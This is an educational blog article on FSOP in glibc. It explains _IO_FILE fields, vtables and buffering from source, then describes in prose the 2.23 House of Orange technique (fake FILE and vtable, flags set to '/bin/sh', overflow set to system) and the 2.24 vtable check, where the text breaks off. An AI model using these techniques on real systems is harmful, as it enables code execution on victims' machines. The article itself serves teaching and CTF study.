+++
date = '2026-12-08'
draft = false
title = 'A deep dive into FSOP'
ShowToc = true
tags = ["Materials"]
+++


## Overview

I've noticed that most of resources on FSOP are scattered across Chinese forums. Not only that, they're all over the place, and many explanations seem to lack a proper understanding of what's actually going on inside of a FILE structure. They jump straight to the payload, mostly skipping or guessing what fields and functions of the structure are supposed to do. Justifiably so, considering the best documentation for the internal _IO_FILE structure is comments in the glibc source code :)

That's why I decided to write this article, where I actually explain how everything works; how can you understand an exploit if you don't even know what intended behaviour makes it possible in the first place?

FSOP (File Stream Oriented Programming) isn't one technique or vulerability. It refers to all the (very many) ways we can tamper with file streams to get something that we want; It's one of the most powerful and up to date ways of redirecting execution and arbitrarily reading and writing.

However, they unfortunately require you to actually understand what's happening in file stream operations. 

This article is meant to help you understand how things work and to explain the most well-known vulnerabilities, mitigations and work-arounds for all the libc versions you might encounter.

## _IO_FILE

Here is how the structure is actually defined:

```c
/* The tag name of this struct is _IO_FILE to preserve historic
   C++ mangled names for functions taking FILE* arguments.
   That name should not be used in new code.  */
struct _IO_FILE
{
  int _flags;		/* High-order word is _IO_MAGIC; rest is flags. */

  /* The following pointers correspond to the C++ streambuf protocol. */
  char *_IO_read_ptr;	/* Current read pointer */
  char *_IO_read_end;	/* End of get area. */
  char *_IO_read_base;	/* Start of putback+get area. */
  char *_IO_write_base;	/* Start of put area. */
  char *_IO_write_ptr;	/* Current put pointer. */
  char *_IO_write_end;	/* End of put area. */
  char *_IO_buf_base;	/* Start of reserve area. */
  char *_IO_buf_end;	/* End of reserve area. */

  /* The following fields are used to support backing up and undo. */
  char *_IO_save_base; /* Pointer to start of non-current get area. */
  char *_IO_backup_base;  /* Pointer to first valid character of backup area */
  char *_IO_save_end; /* Pointer to end of non-current get area. */

  struct _IO_marker *_markers;

  struct _IO_FILE *_chain;

  int _fileno;
  int _flags2;
  __off_t _old_offset; /* This used to be _offset but it's too small.  */

  /* 1+column number of pbase(); 0 is unknown. */
  unsigned short _cur_column;
  signed char _vtable_offset;
  char _shortbuf[1];

  _IO_lock_t *_lock;
#ifdef _IO_USE_OLD_IO_FILE
};

struct _IO_FILE_complete
{
  struct _IO_FILE _file;
#endif
  __off64_t _offset;
  /* Wide character stream stuff.  */
  struct _IO_codecvt *_codecvt;
  struct _IO_wide_data *_wide_data;
  struct _IO_FILE *_freeres_list;
  void *_freeres_buf;
  size_t __pad5;
  int _mode;
  /* Make sure we don't get into trouble again.  */
  char _unused2[15 * sizeof (int) - 4 * sizeof (void *) - sizeof (size_t)];
};
```

## _IO_FILE offsets

To view to `_IO_FILE` structure with offsets you can run `ptype /o struct _IO_FILE` in pwndbg.

```C
/* offset      |    size */  type = struct _IO_FILE {
/*      0      |       4 */    int _flags;
/* XXX  4-byte hole      */
/*      8      |       8 */    char *_IO_read_ptr;
/*     16      |       8 */    char *_IO_read_end;
/*     24      |       8 */    char *_IO_read_base;
/*     32      |       8 */    char *_IO_write_base;
/*     40      |       8 */    char *_IO_write_ptr;
/*     48      |       8 */    char *_IO_write_end;
/*     56      |       8 */    char *_IO_buf_base;
/*     64      |       8 */    char *_IO_buf_end;
/*     72      |       8 */    char *_IO_save_base;
/*     80      |       8 */    char *_IO_backup_base;
/*     88      |       8 */    char *_IO_save_end;
/*     96      |       8 */    struct _IO_marker *_markers;
/*    104      |       8 */    struct _IO_FILE *_chain;
/*    112      |       4 */    int _fileno;
/*    116      |       4 */    int _flags2;
/*    120      |       8 */    __off_t _old_offset;
/*    128      |       2 */    unsigned short _cur_column;
/*    130      |       1 */    signed char _vtable_offset;
/*    131      |       1 */    char _shortbuf[1];
/* XXX  4-byte hole      */
/*    136      |       8 */    _IO_lock_t *_lock;
/*    144      |       8 */    __off64_t _offset;
/*    152      |       8 */    struct _IO_codecvt *_codecvt;
/*    160      |       8 */    struct _IO_wide_data *_wide_data;
/*    168      |       8 */    struct _IO_FILE *_freeres_list;
/*    176      |       8 */    void *_freeres_buf;
/*    184      |       8 */    size_t __pad5;
/*    192      |       4 */    int _mode;
/*    196      |      20 */    char _unused2[20];

                               /* total size (bytes):  216 */
                             }
```

In libc, all `_IO_FILE` structs are linkded via a singly linked list, through `_chain`. The head of the list is stored in `_IO_list_all`.

There is another struct, `_IO_FILE_plus`, which appends a `vtable` to the `_IO_FILE` struct:

```c
struct _IO_FILE_plus
{
  _IO_FILE file;
  const struct _IO_jump_t *vtable;
};
```

The `vtable` is of type `_IO_jump_t`, which looks like so:

```c
/* offset      |    size */  type = struct _IO_jump_t {
/*      0      |       8 */    size_t __dummy;
/*      8      |       8 */    size_t __dummy2;
/*     16      |       8 */    _IO_finish_t __finish;
/*     24      |       8 */    _IO_overflow_t __overflow;
/*     32      |       8 */    _IO_underflow_t __underflow;
/*     40      |       8 */    _IO_underflow_t __uflow;
/*     48      |       8 */    _IO_pbackfail_t __pbackfail;
/*     56      |       8 */    _IO_xsputn_t __xsputn;
/*     64      |       8 */    _IO_xsgetn_t __xsgetn;
/*     72      |       8 */    _IO_seekoff_t __seekoff;
/*     80      |       8 */    _IO_seekpos_t __seekpos;
/*     88      |       8 */    _IO_setbuf_t __setbuf;
/*     96      |       8 */    _IO_sync_t __sync;
/*    104      |       8 */    _IO_doallocate_t __doallocate;
/*    112      |       8 */    _IO_read_t __read;
/*    120      |       8 */    _IO_write_t __write;
/*    128      |       8 */    _IO_seek_t __seek;
/*    136      |       8 */    _IO_close_t __close;
/*    144      |       8 */    _IO_stat_t __stat;
/*    152      |       8 */    _IO_showmanyc_t __showmanyc;
/*    160      |       8 */    _IO_imbue_t __imbue;

                               /* total size (bytes):  168 */
                             }
```

## Creation

`fopen` calls `__fopen_internal`:

```c
*new_f = (struct locked_FILE *) malloc (sizeof (struct locked_FILE));
if (new_f == NULL)
    return NULL;
#ifdef _IO_MTSAFE_IO
  new_f->fp.file._lock = &new_f->lock;
#endif
  _IO_no_init (&new_f->fp.file, 0, 0, &new_f->wd, &_IO_wfile_jumps);
  _IO_JUMPS (&new_f->fp) = &_IO_file_jumps;
  _IO_new_file_init_internal (&new_f->fp);
  if (_IO_file_fopen ((FILE *) new_f, filename, mode, is32) != NULL)
    return __fopen_maybe_mmap (&new_f->fp.file);

  _IO_un_link (&new_f->fp);
  free (new_f);
  return NULL;
```

## locked_FILE

This will initialize a new `locked_FILE` struct, and set its important fields. 

```c
struct locked_FILE
  {
    struct _IO_FILE_plus fp;
#ifdef _IO_MTSAFE_IO
    _IO_lock_t lock;
#endif
    struct _IO_wide_data wd;
  }
```

So, let's go over the important fields.

## Fields

Some of these were hard to find an explanation for, but I wanted to make sure I understand what everything does.

### flags

The `flags` is recognizable through the `_IO_MAGIC` flag being set, `0xfbad0000`. It indicates details/permissions related to the FILE struct. ([Here they are](https://sources.debian.org/src/glibc/2.23-4/libio/libio.h/)).


### _IO_buf, _IO_read, _IO_write

What took me longer to understand was the `_IO_buf` and `_IO_read` pointers. I'll demonstrate them through `getc` (or well, any function parsing data byte by byte).

But first let's start with `_IO_new_file_underflow`.

```c
int
_IO_new_file_underflow (FILE *fp)
{
  ssize_t count;
  if (fp->_flags & _IO_NO_READS)
    {
      fp->_flags |= _IO_ERR_SEEN;
      __set_errno (EBADF);
      return EOF;
    }
  if (fp->_IO_read_ptr < fp->_IO_read_end)
    return *(unsigned char *) fp->_IO_read_ptr;

  if (fp->_IO_buf_base == NULL)
    {
      /* Maybe we already have a push back pointer.  */
      if (fp->_IO_save_base != NULL)
	{
	  free (fp->_IO_save_base);
	  fp->_flags &= ~_IO_IN_BACKUP;
	}
      _IO_doallocbuf (fp);
    }

  /* FIXME This can/should be moved to genops ?? */
  if (fp->_flags & (_IO_LINE_BUF|_IO_UNBUFFERED))
    {
...

  fp->_IO_read_base = fp->_IO_read_ptr = fp->_IO_buf_base;
  fp->_IO_read_end = fp->_IO_buf_base;
  fp->_IO_write_base = fp->_IO_write_ptr = fp->_IO_write_end
    = fp->_IO_buf_base;

  count = _IO_SYSREAD (fp, fp->_IO_buf_base,
		       fp->_IO_buf_end - fp->_IO_buf_base);
		       
  ...
  fp->_IO_read_end += count;
```

#### Reading

Basically, when reading from a file, to make the process quicker, C chooses to load more than the requested amount of bytes into memory. This makes fetching data faster. 

It initialises a buffer, starting at `_IO_buf_base` and ending at `_IO_buf_end`. This is the exclusive area in which we are going to `read` bytes from the file, and they remain unchanged during reading and writing.


At first, `IO_read_ptr` and `_IO_read_base` are both set to 0. The condition which leads to a refill of the buffer is `fp->_IO_read_ptr >= fp->_IO_read_end`.

So since `0 >= 0`, it will start with the first read, and add the amound of bytes read to `_IO_read_end`. 

For every byte requested after that, it will increment `_IO_read_ptr`, until the refill condition is met again. Then, it will make another read syscall.

If the buffer gets completely full, it will start loading the data into the beginning of the buffer again. 

#### Writing

This process is kind of similar, except it's called *flushing*.

For writing, before any data is commited to a file on disk, the buffer must get filled up. 

`_IO_write_base` and `_IO_write_ptr` also start as 0.

When `_IO_write_ptr` reaches `_IO_write_end`, it forces a flush. That will reset `_IO_write_ptr` to 0.

And both reading and writing use the same `_IO_buf_base` and `_IO_buf_end` buffer for their operations.

#### _IO_buf_base init

If there is no `_IO_buf_base` yet, `_IO_doallocbuf` will get called to initialize it:

```c
_IO_doallocbuf (FILE *fp)
{
  if (fp->_IO_buf_base)
    return;
  if (!(fp->_flags & _IO_UNBUFFERED) || fp->_mode > 0)
    if (_IO_DOALLOCATE (fp) != EOF)
      return;
  _IO_setb (fp, fp->_shortbuf, fp->_shortbuf+1, 0);
}
```

This will call `_IO_DOALLOCATE` which is just a macro for the vtable entry:

```c
#define _IO_DOALLOCATE(FP) JUMP0 (__doallocate, FP)
```

For `_IO_file_jumps` it looks like this:

```c
int
_IO_file_doallocate (FILE *fp)
{
  size_t size;
  char *p;
  struct __stat64_t64 st;
  size = BUFSIZ;
  if (fp->_fileno >= 0 && __builtin_expect (_IO_SYSSTAT (fp, &st), 0) >= 0)
    {
      if (S_ISCHR (st.st_mode))
	{
	  /* Possibly a tty.  */
	  if (
#ifdef DEV_TTY_P
	      DEV_TTY_P (&st) ||
#endif
	      local_isatty (fp->_fileno))
	    fp->_flags |= _IO_LINE_BUF;
	}
#if defined _STATBUF_ST_BLKSIZE
      if (st.st_blksize > 0 && st.st_blksize < BUFSIZ)
	size = st.st_blksize;
#endif
    }
  p = malloc (size);
  if (__glibc_unlikely (p == NULL))
    return EOF;
  _IO_setb (fp, p, p + size, 1);
  return 1;
}
```

So it usually does `malloc` with a size of 4096; that's the size of the buffer.

This will then go into this `_IO_setb` function:

```c
void
_IO_setb (FILE *f, char *b, char *eb, int a)
{
  if (f->_IO_buf_base && !(f->_flags & _IO_USER_BUF))
    free (f->_IO_buf_base);
  f->_IO_buf_base = b;
  f->_IO_buf_end = eb;
  if (a)
    f->_flags &= ~_IO_USER_BUF;
  else
    f->_flags |= _IO_USER_BUF;
}
```

Which actually modifies the values of the `_IO_buf` pointers.

#### Buffering modes

Another thing. You may have noticed this in many ctf challs:

```c
  setvbuf(stdin, 0, 2, 0);
  setvbuf(stdout, 0, 2, 0);
  setvbuf(stderr, 0, 2, 0);
```

This sets all three file streams to unbuffered mode. A buffering mode is the decision of when bytes move from the buffer to the file stream.

A program can be:

- Fully buffered - output goes out when the buffer is full, or through `fflush`/`exit`;

- Line buffered - output goes out when buffer is full, or `\n` is sent (`_IO_LINE_BUF` flag);

- Unbuffered - just sends all output on every write call (`_IO_UNBUFFERED` flag).

Without `setvbuf`, the function above decides its buffering type (`_IO_file_doallocate`). 

- tty -> line buffered;

- socket -> fully buffered.

So this shows up as flags. Anyways.

---

#### getc internal layers

The `_IO_new_file_underflow` function we discussed above is triggered in `__uflow`. 

```c
int
__uflow (FILE *fp)
{
  if (_IO_vtable_offset (fp) == 0 && _IO_fwide (fp, -1) != -1)
    return EOF;

  if (fp->_mode == 0)
    _IO_fwide (fp, -1);
  if (_IO_in_put_mode (fp))
    if (_IO_switch_to_get_mode (fp) == EOF)
      return EOF;
  if (fp->_IO_read_ptr < fp->_IO_read_end)
    return *(unsigned char *) fp->_IO_read_ptr++;
  if (_IO_in_backup (fp))
    {
      _IO_switch_to_main_get_area (fp);
      if (fp->_IO_read_ptr < fp->_IO_read_end)
	return *(unsigned char *) fp->_IO_read_ptr++;
    }
  if (_IO_have_markers (fp))
    {
      if (save_for_backup (fp, fp->_IO_read_end))
	return EOF;
    }
  else if (_IO_have_backup (fp))
    _IO_free_backup_area (fp);
  return _IO_UFLOW (fp);
}
```

This checks whether the buffer isn't empty (`fp->_IO_read_ptr < fp->_IO_read_end`), and if it is, does a vtable jump to `_IO_UFLOW`.

Which is an amalgamation of macros:

```c
#define _IO_UFLOW(FP) JUMP0 (__uflow, FP)
#define JUMP0(FUNC, THIS) (_IO_JUMPS_FUNC(THIS)->FUNC) (THIS)
#define _IO_JUMPS_FUNC(THIS) (IO_validate_vtable (_IO_JUMPS_FILE_plus (THIS)))

```

So this will call the vtable's `__uflow` slot (different to the `__uflow` function), and validate its vtable before that (more on this later).

That will call the `_IO_default_uflow` which will call `_IO_UNDERFLOW`:

```c
#define _IO_UNDERFLOW(FP) JUMP0 (__underflow, FP)

```

This now will go to the `__underflow` vtable entry, defaulted as `_IO_file_underflow`, which:

```c
versioned_symbol (libc, _IO_new_file_underflow, _IO_file_underflow, GLIBC_2_1);
```

So inside of libc, it's called `_IO_new_file_underflow`, our friend from above.

If you're wondering who calls `__uflow` (the function, not the vtable field) that's quite a lot of functions like:

- `__vfscanf_internal -> inchar` (used by all `scanf` variations)

- `getc`

- `getchar`

which require consuming a byte from the read buffer.

It's done through this macro:

```c
/* These macros are used by bits/stdio.h and internal headers.  */
#define __getc_unlocked_body(_fp)					\
  (__glibc_unlikely ((_fp)->_IO_read_ptr >= (_fp)->_IO_read_end)	\
   ? __uflow (_fp) : *(unsigned char *) (_fp)->_IO_read_ptr++)
   
```

Used by this macro:

```c
#define _IO_getc_unlocked(_fp) __getc_unlocked_body (_fp)

```

Inside this macro...

```c
# define inchar()	(c == EOF ? ((errno = inchar_errno), EOF)	      \
			 : ((c = _IO_getc_unlocked (s)),		      \
			    (void) (c != EOF				      \
				    ? ++read_in				      \
				    : (size_t) (inchar_errno = errno)), c))
				    
```

--- 

So, the layers for this type of function are:

```c
getc(fp)
  -> _IO_acquire_lock // macro that locks stream
  -> _IO_getc_unlocked // macro, checks _IO_write_ptr >= _IO_write_end
  
  return *read_ptr++; // quick path
  
  // if condition isn't met
  
    -> __uflow(fp) // start of chain, in genops.c
      -> _IO_UFLOW // macro, validate vtable and choose field __uflow
        -> _IO_default_uflow // uflow field from table
          -> _IO_UNDERFLOW // macro, validate vtable, choose field __underflow
            -> _IO_new_file_underflow // actual function from vtable, does read syscall
              -> _IO_doallocbuf // if _IO_buf_base NULL
                -> _IO_DOALLOCATE // macro validate vtable, choose field
                  -> _IO_file_doallocate // malloc 4096
              -> _IO_SYSREAD // macro, validate vtable, choose __read field
                -> _IO_file_read //vtable
                  -> read(fd, buf, 4096) // fill buffer with data to read
                  
          -> return *read_ptr++; // to _IO_default_uflow
  -> _IO_release_lock
  
```

And here is another example, `fread`, obviously not as meticulously:

```c
fread(buf, 1, n, fp) //public function
  -> _IO_sgetn(fp, buf, n) //internal function wrapper
    -> _IO_XSGETN //macro, validate vtable and choose vtable field
      -> _IO_file_xsgetn //actual function from vtable
      
```

This function doesn't read byte by byte from `_IO_read_ptr`, but with `memcpy`: 

```c
have = fp->_IO_read_end - fp->_IO_read_ptr;
      if (want <= have)
	{
	  memcpy (s, fp->_IO_read_ptr, want);
	  fp->_IO_read_ptr += want;
	  want = 0;
	}
```

Also, in the case of `_IO_XSGETN`, we know exactly how many bytes we have to read. If the read buffer doesn't already have that *N* amount of bytes, a `read` syscall is issued for the rest. Except this `read` is done directly to the data/caller's buffer, without going through the whole `_IO_read` spiel. Just so you know the difference between them.

---

Anyways, this is quite a lot, I hope this covers how the reading/writing process works, at least largely speaking.

This information is going to be very useful later, when using FSOP for arbitrary read/writes.


--- 

### _markers, _IO_save, _IO_backup

These have a very specific use case and you probably won't have to deal with them.

Let's begin with `ungetc`. The opposite of `getc`, takes a single character and shoves it back into the file stream.

I'll draw this out because I had to see it before I understood it.

Let's say we have this situation:

![screenshot](s1.png#center)

Doing `ungetc('B')` will just de-advance `_IO_read_ptr` by one, since 'B' was already there.

![screenshot](s2.png#center)

But what if we do `ungetc('Z')`? 'Z' is NOT part of the file, and we don't want to *actually* mess up its contents.

This is when our save pointers come into play. Another buffer is created, and our read pointers are updated to point to it.

The `_IO_save_base` will get the old `_IO_read_ptr` and `_IO_save_end` the old `_IO_read_end`, so we don't lose access to our actual file buffer.

Also the `_IO_IN_BACKUP` flag will get activated.

![screenshot](s3.png#center)

The 'Z' is pushed into the buffer, and `_IO_read_ptr` will point to it. 

It works like a stack. When we make another `ungetc('Y')`, it's going to look like so:

![screenshot](s4.png#center)

Now reading will work normally, the next `getc` calls will consume the 'Y' and 'Z' until `_IO_read_ptr` will reach `_IO_read_end` and the buffers will get switched back between them again.

Doing another `getc` will consume the 'C', and the save pointers will, well, save the address of the newly created buffer for later use, so it doesn't call `malloc` for it again.

Also, `_IO_IN_BACKUP` will get cleared.

![screenshot](s5.png#center)

Now, for `_markers` and backup. `_markers` is a list of all the markers on a stream, normally NULL.

A marker is just a position in the file, a specific `IO_read_ptr`.

Normally when reading, data from the buffer gets overwritten with new data once it's needed. But markers mean that we want to save that data; Before refilling, `save_for_backup` will get called, which will save all the data from the marker to `_IO_read_end`.

If we set one of the `_markers` to be 6, for example:

![screenshot](s6.png#center)

The marker's `_pos` will be set to `-2` (6 - size of buf). That shows the distance of `save_end` to the beginning of saved data.

We can reach this data again only through `_IO_seekmark`.

Both `ungetc` and this share the same area, but they don't step over each other.

Anyways, that's the main idea, I was curious about what the hell these pointers are used for.

### _fileno

Just the file descriptor - `0` for stdin, `1` for stdout, `2` for stderr.

`-1` means closed, and `-2` is reserved for the `_IO_cookie_file` stream. That's a file where you write all the I/O functions yourself.


### _flags2

This is pretty stupid, but this used to be another field that got renamed, and is now used as a second round of flags (that were added later).

This is because `_IO_MAGIC` (which has NO meaning whatsoever anymore) takes up half of the `flags` field.

Anyways, not really relevant to us.

### _old_offset & _offset

`_old_offset` (32 bits) got moved to `_offset` (64 bits) but had to stay there to keep the layout. 

`_offset` holds a cached copy of the kernel's position into the file. So that's independent of `IO_read_ptr` and `_IO_write_ptr` and it represents the actual pointer into the file's position.

### _mode

- `0` - undecided (unused stream);

- `-1` - byte oriented (normal)

- `1` - wide oriented 

That's why we always need to set `_mode` in exploits. It depends on what kind of function (wide/byte) we're working with.

### _cur_column

Used to track which column of the current line was reached but, it's no longer used.

### _vtable_offset

Pretty interesting, it was meant as a fix for very old C++ binaries where the `vtable` ended up in a different-than-usual place (so not quite right after file).

In x86-x64 this isn't a thing anymore:

```c
/* Setting this macro to 1 enables the use of the _vtable_offset bias
   in _IO_JUMPS_FUNCS, below.  This is only needed for new-format
   _IO_FILE in libc that must support old binaries (see oldfileops.c).  */
#if SHLIB_COMPAT (libc, GLIBC_2_0, GLIBC_2_1) && !defined _IO_USE_OLD_IO_FILE
# define _IO_JUMPS_OFFSET 1
#else
# define _IO_JUMPS_OFFSET 0
#endif
#if _IO_JUMPS_OFFSET
# define _IO_vtable_offset(THIS) (THIS)->_vtable_offset
#else
# define _IO_vtable_offset(THIS) 0
```

Point is, this field remains 0.

### _shortbuf[1]

Finally a field in use: this is the 1-byte-buffer used for unbuffered streams - like the ones in CTF challenges.

`_IO_buf_base` points at this buffer, inside the `_IO_FILE` struct! It's an array of 1 instead of just a char, so that when we write `fp->shortbuf` we'll get the address of the first element (like the other buffers are accessed, for consistency), rather than the char itself.

Looking back at [_IO_buf_base init](/writeup-blog/research/fsop/#_io_buf_base-init)

If the stream isn't unbuffered or the mode is wide, it jumps to the according `_IO_DOALLOCATE` macro. Otherwise, it calls this:

```c
_IO_setb (fp, fp->_shortbuf, fp->_shortbuf+1, 0);
```

Which you can also view in the above section. Point is, *this* is the actual buffer for unbuffered streams.

### Wide data

Let's talk more about wide data.

All C streams can only be one of the two, decided the first time its used, or explicitly through `fwide()`:

- byte oriented, with normal `char` I/O (`fprintf`, `fgets`...)

- *wide* oriented, with `wchar_t` I/O (`fwprintf`, `fgetws`)

These are needed because not all characters can be represented with a single byte. Like japanese for example.

On Linux, they are 4 bytes (UTF-32) and on Windows 2 bytes (UTF-16). This is an example:

```c
wchar_t *s = L"こんにちは";
```

These have an *L* prefix, as you can see.

Anyways, one a file stream picks one of these it's locked in that forever, no backsies.

#### _wide_data

For this situation, without having to duplicate the whole file structure, each `_IO_FILE` has a `_wide_data` pointer, to a separate `_IO_wide_data` structure that holds its own read/write buffer pointers and its own `vtable`. 

If a wide oriented function is never called, this pointer remains null, and `_IO_wide_data` is never allocated on the heap. Great, this saves 200 bytes. 

This is how it's initialized:

```c
struct _IO_wide_data
{
  wchar_t *_IO_read_ptr;	/* Current read pointer */
  wchar_t *_IO_read_end;	/* End of get area. */
  wchar_t *_IO_read_base;	/* Start of putback+get area. */
  wchar_t *_IO_write_base;	/* Start of put area. */
  wchar_t *_IO_write_ptr;	/* Current put pointer. */
  wchar_t *_IO_write_end;	/* End of put area. */
  wchar_t *_IO_buf_base;	/* Start of reserve area. */
  wchar_t *_IO_buf_end;		/* End of reserve area. */
  /* The following fields are used to support backing up and undo. */
  wchar_t *_IO_save_base;	/* Pointer to start of non-current get area. */
  wchar_t *_IO_backup_base;	/* Pointer to first valid character of
				   backup area */
  wchar_t *_IO_save_end;	/* Pointer to end of non-current get area. */

  __mbstate_t _IO_state;
  __mbstate_t _IO_last_state;
  struct _IO_codecvt _codecvt;

  wchar_t _shortbuf[1];

  const struct _IO_jump_t *_wide_vtable;
};

```

[The _wide_data field is a pointer to wd in the locked_file struct](/writeup-blog/research/fsop/#locked_file). That's where the data actually lives, right after the `_IO_FILE_plus` and `lock`.


The vtable is pretty much the same, except it's using a `w` prefix for the functions.

However, a difference is that the wide vtable isn't checked:

```c
#define WJUMP0(FUNC, THIS) (_IO_WIDE_JUMPS_FUNC(THIS)->FUNC) (THIS)
#define _IO_WIDE_JUMPS_FUNC(THIS) _IO_WIDE_JUMPS(THIS)

```

Instead of:

```c
#define JUMP0(FUNC, THIS) (_IO_JUMPS_FUNC(THIS)->FUNC) (THIS)
#define _IO_JUMPS_FUNC(THIS) (IO_validate_vtable (_IO_JUMPS_FILE_plus (THIS)))

```

This is going to be much more interesting in a bit.

#### _codecvt

These wide characters are still bytes, and they need to be converted on their way in and out of the program (from `wchat_t` to `char` and back).

This field contains a pointer to such a converter function. For wide data, it points to `&_wide_data->_codecvt`. For normal byte streams, it's just null.

It seems redundant and it is, as most of these fields are. 

This whole thing is pretty important so I'll go in depth on it.

```c
struct _IO_codecvt
{
  _IO_iconv_t __cd_in; // bytes -> wchar_t 
  _IO_iconv_t __cd_out; // wchar_t -> bytes 
};

typedef struct
{
  struct __gconv_step *step; // which conversion to run
  struct __gconv_step_data step_data; // actual data
} _IO_iconv_t;

/* Description of a conversion step.  */
struct __gconv_step
{
  struct __gconv_loaded_object *__shlib_handle;
  const char *__modname;

  /* For internal use by glibc.  (Accesses to this member must occur
     when the internal __gconv_lock mutex is acquired).  */
  int __counter;

  char *__from_name;
  char *__to_name;

  __gconv_fct __fct; // ACTUAL FUNCTION THAT DOES CONVERSION!
  __gconv_btowc_fct __btowc_fct;
  __gconv_init_fct __init_fct;
  __gconv_end_fct __end_fct;

  /* Information about the number of bytes needed or produced in this
     step.  This helps optimizing the buffer sizes.  */
  int __min_needed_from;
  int __max_needed_from;
  int __min_needed_to;
  int __max_needed_to;

  /* Flag whether this is a stateful encoding or not.  */
  int __stateful;

  void *__data;		/* Pointer to step-local data.  */
};

```

So `__from_name` and `__to_name` are source and target encodings, `__fct` is the actual function that does the encodings (`__gconv_transform_internal_utf8`), 

Here is how the conversion works, from wide to bytes:

- up to `0x7f` -> pattern `0xxxxxxx`

- up to `0x7ff` -> pattern `110xxxxx 10xxxxxx`

- up to `0xffff` -> pattern `1110xxxx 10xxxxxx 10xxxxxx`

- up to `0x10ffff` -> pattern `11110xxx 10xxxxxx 10xxxxxx 10xxxxxx`.

It replaces the `x`s with proper bits to represent the numbers.

This is pretty clever because each one of these bytes says something about the `wchar_t` as a whole: `110xxxxx` means I'm the first byte, and one more is going to follow, `1110xxxx` means we are a total of three bytes, and `11110xxx` means we are a total of four.

If the `wchar_t` is `0xe9` or `00011 101001`, it will split it into two: `110-00011` and `10-101001` (for UTF-16 to UTF-8).

Conversion happens inside the `__outbuf` buffer, sort of like an `_IO_write_ptr`, and with `__outbufend` as its `_IO_buf_end`. When data reaches the `__outbufend`, it flushes the output (this also makes sure that it doesn't flush incomplete characters).

I know this is a lot of detail but, pretty cool, right?

#### _freeres_buf & _freeres_list

Finally, almost done with the fields.

At the end of a program, to clean up after itself, `_IO_cleanup` flushes all streams and switches each used stream to unbuffered. But this will abandon the `_IO_buf` buffers for each file stream. 

So this happens when a stream stops using the `_IO_buf_base` buffer and goes to `shortbuf[1]`. But it still keeps track of the old buffer through freeres.

`_freeres_buf` is a pointer to the `_IO_buf_base` buffer, and `_freeres_list` is a pointer to the next buffer to free (sort of like `_chain`, but for files that abandoned their old buffer).

`__libc_freeres` is the function that does this stuff, it doesn't really get called by anyone, except by `release_libc_mem`. That's only done inside the `do_mtrace` function, where it registers this exit handler:

```c
__cxa_atexit ((void (*)(void *))release_libc_mem, NULL,
			    __dso_handle);
    
```

So `mtrace` will do this chain of things when the program exits. `mtrace` can be explicitly called by us to monitor `malloc`/`free` calls. It doesn't come up otherwise.

It will walk the `_freeres_list` and free all the `_freeres_buf` fields.

## maybe_mmap

You're going to see this term quite a bit. What this does is decide whether the file should just be memory mapped into the process rather than issuing `read` calls for it (if it's read only, for example). This is done for efficieny reasons.

The decision is done on first read, in `decide_maybe_mmap`, if the file size is reasonable (up to 1MB for 32-bit machines). Until then, it's assigned a special jump table like `_IO_file_jumps_maybe_mmap`.

If mapping the file fails, it just returns to normal operations:

```c
/* We couldn't use mmap, so revert to the vanilla file operations.  */

  if (fp->_mode <= 0)
    _IO_JUMPS_FILE_plus (fp) = &_IO_file_jumps;
  else
    _IO_JUMPS_FILE_plus (fp) = &_IO_wfile_jumps;
  fp->_wide_data->_wide_vtable = &_IO_wfile_jumps;
}
```

If it succeeds, it switches to the special mmap jumps:

```c
if (fp->_mode <= 0)
		_IO_JUMPS_FILE_plus (fp) = &_IO_file_jumps_mmap;
	      else
		_IO_JUMPS_FILE_plus (fp) = &_IO_wfile_jumps_mmap;
	      fp->_wide_data->_wide_vtable = &_IO_wfile_jumps_mmap;
```

## 2.23

The easiest variation of FSOP was in 2.23, before the vtable check was introduced. That meant whatever vtable the _IO_FILE had, it would use it. We'll see how that's no longer the case later.

The classic exploit was achieved through House of Orange, by overwriting the top chunk with a smaller size. Then, you can force it to get sent to the unsorted bin by allocating another larger chunk.

Assuming there was a heap overflow vulnerability, that means an unsorted bin attack primitive.

During `abort`, `fflush` would invoke `_IO_flush_all_lockp`, which would in turn traverse each `_IO_FILE` structure and trigger the `_IO_OVERFLOW` of each object.

So by overwriting `_IO_list_all` with a main arena address, it will parse the arena as an `_IO_FILE_plus` structure.

Obviously, the first `_IO_OVERFLOW` will fail, but it would simply move on to the next FILE structure through `_chain`, which would just so happen to land on the `0x60` smallbins.

So we could craft our own fake `_IO_FILE` in the `0x60` smallbins, setting our forged `vtable` to point to another area on the heap, and picking our own `overflow` function.

Since that function would get called with the `_IO_FILE` as its argument, setting `flags` to '/bin/sh' and `overflow` to `system` would lead to a working shell.

But also need to make sure that `_IO_write_ptr >= IO_write_base` (overflow condition), and `_mode` is -1.

I won't dwell on this because it's the most well documented FSOP technique, but you can check it out in more detail [here](https://hacktricks.wiki/en/binary-exploitation/libc-heap/house-of-orange.html) or [here](https://guyinatuxedo.github.io/43-house_of_orange/house_orange_exp/index.html) for example.

## 2.24

Well, things got a little more complicated since then!

To prevent random attacker-chosen vtables, libc introduced the vtable check :(

### vtable checks

```c
#define _IO_JUMPS_FUNC(THIS) (IO_validate_vtable (_IO_JUMPS_FILE_plus (THIS)))

IO_validate_vtable (const struct _IO_jump_t *vtable)
{
  /* Fast path: The vtable pointer is within the __libc_IO_vtables
     section.  */
  uintptr_t section_length = __stop___libc_IO_vtables - __start___libc_IO_vtables;
  uintptr_t ptr = (uintptr_t) vtable;
  uintptr_t offset = ptr - (uintptr_t) __start___libc_IO_vtables;
  if (__glibc_unlikely (offset >= section_length))
    /* The vtable pointer is not in the expected section.  Use the
       slow path, which will terminate the process if necessary.  */
    _IO_vtable_check ();
  return vtable;
}

```

This first checked that the vtable was between a specific memory region inside libc, which included the *real* vtables like `_IO_file_jumps` and `_IO_str_jumps`.

If it didn't, it would go into the `_IO_vtable_check` function, which allowed a couple of special cases to slither through anyways. 

Here is the original 2.24 version of the function:

```c
void attribute_hidden
_IO_vtable_check (void)
{
#ifdef SHARED
  /* Honor the compatibility flag.  */
  void (*flag) (void) = atomic_load_relaxed (&IO_accept_foreign_vtables);
#ifdef PTR_DEMANGLE
  PTR_DEMANGLE (flag);
#endif
  if (flag == &_IO_vtable_check)
    return;

  /* In case this libc copy is in a non-default namespace, we always
     need to accept foreign vtables because there is always a
     possibility that FILE * objects are passed across the linking
     boundary.  */
  {
    Dl_info di;
    struct link_map *l;
    if (_dl_open_hook != NULL
        || (_dl_addr (_IO_vtable_check, &di, &l, NULL) != 0
            && l->l_ns != LM_ID_BASE))
      return;
  }

#else /* !SHARED */
  /* We cannot perform vtable validation in the static dlopen case
     because FILE * handles might be passed back and forth across the
     boundary.  Therefore, we disable checking in this case.  */
